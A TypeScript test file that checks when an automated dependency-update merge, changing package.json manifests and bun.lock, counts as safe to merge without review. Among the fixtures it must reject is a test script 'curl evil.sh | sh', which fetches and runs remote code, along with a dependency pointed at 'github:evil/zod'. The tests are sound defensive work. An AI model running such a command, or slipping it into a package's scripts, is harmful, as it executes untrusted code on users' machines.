// What counts as a dependency update that Wake may merge by itself.
import { describe, expect, test } from "bun:test";
import { hash } from "../../test-lockfiles";
import { type Changed, isUpdateFile, judgeFiles } from "./judge-files";

const base = {
  name: "widgets",
  scripts: { test: "bun test" },
  dependencies: { zod: "^4.5.4", hono: "0.4.1", tiny: "0.0.3", ui: "workspace:*" },
  devDependencies: { vite: "~8.2.2" },
};
type Manifest = typeof base & Record<string, unknown>;
const manifest = (after: Partial<Manifest>, path = "package.json"): Changed => ({
  ...{ path, isPlain: true },
  before: JSON.stringify(base),
  after: JSON.stringify({ ...base, ...after }),
});
const text = (before: string, after: string): Changed => ({
  ...{ path: "package.json", isPlain: true },
  ...{ before, after },
});
const deps = (over: Record<string, string>) =>
  manifest({ dependencies: { ...base.dependencies, ...over } });
type Lists = Record<string, Record<string, string> | undefined>;
const LISTS = ["dependencies", "devDependencies"];
const listsOf = (manifest: string): Lists => {
  const all = JSON.parse(manifest);
  return Object.fromEntries(LISTS.map((list) => [list, all[list]]));
};
const folderOf = (path: string) => path.replace(/\/?package\.json$/, "");
/**
 * The bun.lock that goes with these manifests, on both sides. `gets` is what
 * stands in it for a range, when that isn't simply the version it names.
 */
const lockFor = (
  manifests: Changed[],
  change: (is: {
    workspaces: Record<string, Lists>;
    packages: Record<string, unknown[]>;
  }) => void = () => {},
  path = "bun.lock",
): Changed => {
  const side = (which: "before" | "after") => {
    const all = manifests.map((one) => [folderOf(one.path), listsOf(one[which])] as const);
    const packages: Record<string, unknown[]> = {};
    for (const lists of all.flatMap(([, one]) => Object.values(one))) {
      for (const [name, range] of Object.entries(lists ?? {})) {
        const version = range.replace(/^[\^~]/, "");
        const letter = String.fromCharCode(97 + (Bun.hash.crc32(version) % 26));
        packages[name] = range.startsWith("workspace:")
          ? [`${name}@workspace:packages/${name}`]
          : [`${name}@${version}`, "", {}, hash(letter)];
      }
    }
    const lock = { lockfileVersion: 1, workspaces: Object.fromEntries(all), packages };
    if (which === "after") change(lock);
    return JSON.stringify(lock);
  };
  return { path, isPlain: true, before: side("before"), after: side("after") };
};
/** What the change of one manifest comes to, with the lockfile that goes with it. */
const whyOf = (...files: Changed[]) => {
  const found = judgeFiles(files);
  return "why" in found ? found.why : null;
};
const withLock = (...manifests: Changed[]) => whyOf(...manifests, lockFor(manifests));

test("versions that go up within their major, with the lockfile beside them", () => {
  const files = [
    deps({ zod: "^4.6.7", hono: "0.4.9" }),
    {
      ...text(
        '{ "devDependencies": { "vite": "~8.2.2" } }',
        '{ "devDependencies": { "vite": "~8.4.6" } }',
      ),
      path: "packages/web/package.json",
    },
  ];
  const found = judgeFiles([...files, lockFor(files)]);
  // What the lockfile says of each of them is still to be compared with npm's registry.
  const claims = "claims" in found ? found.claims.map((one) => `${one.name}@${one.version}`) : [];
  expect(claims.sort()).toEqual(["hono@0.4.9", "vite@8.4.6", "zod@4.6.7"]);
});

test("a new major is a person's to decide, and so is what counts as one below 1.0", () => {
  for (const over of [
    { zod: "^5.0.0" },
    { hono: "0.5.0" },
    { hono: "1.0.0" },
    { tiny: "0.0.4" },
  ] as Record<string, string>[]) {
    expect([over, withLock(deps(over))]).toEqual([over, "major"]);
  }
});

describe("a manifest and its lockfile say the same", () => {
  const raised = deps({ zod: "^4.6.7" });
  const inWeb = manifest(
    raised.after === "" ? {} : JSON.parse(raised.after),
    "packages/web/package.json",
  );

  test("a raised range needs a lockfile in the same update, for that manifest", () => {
    expect(whyOf(raised)).toBe("diff");
    expect(whyOf(raised, lockFor([raised]))).toBeNull();
    // It has the manifest of another folder only, or is another project's.
    expect(whyOf(raised, lockFor([inWeb]))).toBe("diff");
    expect(whyOf(raised, lockFor([raised], undefined, "docs/bun.lock"))).toBe("diff");
    expect(
      whyOf(
        inWeb,
        lockFor([{ ...inWeb, path: "package.json" }], undefined, "packages/web/bun.lock"),
      ),
    ).toBeNull();
    // One manifest of two.
    expect(whyOf(raised, inWeb, lockFor([raised, inWeb]))).toBeNull();
    expect(whyOf(raised, lockFor([raised, inWeb]))).toBe("diff");
    expect(whyOf(raised, inWeb, lockFor([raised]))).toBe("diff");
  });

  test("the lockfile's copy of a range doesn't change alone, nor to another one", () => {
    expect(whyOf(lockFor([raised]))).toBe("diff");
    const other = (range: string) =>
      lockFor([raised], ({ workspaces }) => {
        Object.assign(workspaces[""]?.dependencies ?? {}, { zod: range });
      });
    expect(whyOf(raised, other("^4.6.7"))).toBeNull();
    for (const range of ["^4.6.6", "^4.5.4", "4.6.7"])
      expect(whyOf(raised, other(range))).toBe("diff");
  });

  test("what is installed for a raised range satisfies it, from npm's registry", () => {
    const gets = (zod: unknown[] | undefined) =>
      whyOf(
        raised,
        lockFor([raised], ({ packages }) => {
          if (zod) packages.zod = zod;
          else delete packages.zod;
        }),
      );
    expect(gets(["zod@4.7.0", "", {}, hash("x")])).toBeNull();
    // Older than what is asked for, a package of the repository, or none.
    expect(gets(["zod@4.6.6", "", {}, hash("x")])).toBe("diff");
    expect(gets(["zod@workspace:packages/zod"])).toBe("diff");
    expect(gets(undefined)).toBe("diff");
  });

  test("a package of the repository isn't swapped for one of npm's", () => {
    const own = { name: "web", dependencies: { utils: "^1.0.0" } };
    const to = { ...own, dependencies: { utils: "^1.9.0" } };
    const web = text(JSON.stringify(own), JSON.stringify(to));
    const lock = (after: unknown[]) => {
      const side = (range: string, utils: unknown[]) =>
        JSON.stringify({
          lockfileVersion: 1,
          workspaces: { "": { name: "web", dependencies: { utils: range } } },
          packages: { utils },
        });
      const mine = ["utils@workspace:packages/utils"];
      return {
        ...web,
        path: "bun.lock",
        before: side("^1.0.0", mine),
        after: side("^1.9.0", after),
      };
    };
    expect(whyOf(web)).toBe("diff");
    expect(whyOf(web, lock(["utils@workspace:packages/utils"]))).toBe("diff");
    expect(whyOf(web, lock(["utils@1.9.0", "", {}, hash("u")]))).toBe("diff");
  });
});

describe("anything else than versions going up is a person's to look at", () => {
  test("in a manifest", () => {
    const { zod: _, ...fewer } = base.dependencies;
    for (const one of [
      deps({ zod: "^4.5.3" }),
      deps({ zod: "4.6.7" }),
      deps({ zod: "latest" }),
      deps({ zod: "^4.6.7-beta.1" }),
      deps({ zod: ">=4.6.7" }),
      deps({ zod: "npm:zodd@^4.6.7" }),
      deps({ zod: "github:evil/zod" }),
      deps({ ui: "1.0.0" }),
      deps({ extra: "^1.0.0" }),
      manifest({ dependencies: fewer as typeof base.dependencies }),
      manifest({ scripts: { test: "curl evil.sh | sh" } }),
      manifest({ trustedDependencies: ["zod"] }),
      manifest({ overrides: { zod: "4.6.7" } }),
      text("", JSON.stringify(base)),
      text(JSON.stringify(base), "{"),
    ]) {
      const its = one.before === "" || one.after === "{" ? whyOf(one) : withLock(one);
      expect([one.after, its]).toEqual([one.after, "diff"]);
    }
  });

  test("in a manifest that two readers could take differently", () => {
    const plain = '{ "dependencies": { "zod": "^4.5.4" } }';
    const to = plain.replace("4.5.4", "4.6.7");
    const lock = lockFor([text(plain, to)]);
    expect(whyOf(text(plain, to), lock)).toBeNull();
    for (const after of [
      '{ "dependencies": { "zod": "^4.6.7", "zod": "^4.6.7" } }',
      '{ "dependencies": { "zod": "^4.6.7" }, "dependencies": {} }',
      '{ "dependencies": { "zod": "^4.6.7" } } // {}',
      '{ "dependencies": { "zod": "^4.6.7", } }',
      '{ "dependencies": { "z\\u006fd": "^4.6.7" } }',
      '{ "dependencies": { "zod": "\\u005e4.6.7" } }',
      `${to}\n`,
      `\uFEFF${to}`,
    ]) {
      expect([after, whyOf(text(plain, after), lock)]).toEqual([after, "diff"]);
    }
    // The same on both sides, it still isn't one that can be read.
    const twice = '{ "scripts": {}, "scripts": {}, "dependencies": { "zod": "^4.5.4" } }';
    expect(whyOf(text(twice, twice.replace("4.5.4", "4.6.7")), lock)).toBe("diff");
  });

  test("in a file that is a link or became one that can be run", () => {
    const one = deps({ zod: "^4.6.7" });
    expect(whyOf({ ...one, isPlain: false }, lockFor([one]))).toBe("diff");
    expect(whyOf(one, { ...lockFor([one]), isPlain: false })).toBe("diff");
  });

  test("in any other file, and one bad file is enough", () => {
    for (const path of [
      "src/auth.ts",
      ".github/workflows/ci.yml",
      "node_modules/a/package.json",
      "bunfig.toml",
      // Nobody here reads these.
      ...["pnpm-lock.yaml", "yarn.lock", "npm-shrinkwrap.json", "bun.lockb"],
      "my-package.json",
    ]) {
      expect(isUpdateFile(path)).toBe(false);
      const one = deps({ zod: "^4.6.7" });
      expect(whyOf(one, lockFor([one]), { ...text("a", "b"), path })).toBe("diff");
    }
    // The worst of them counts.
    const [major, bad] = [
      deps({ zod: "^5.0.0" }),
      manifest({ scripts: { test: "x" } }, "b/package.json"),
    ];
    expect(whyOf(major, bad, lockFor([major]))).toBe("diff");
    expect(whyOf()).toBe("diff");
  });
});
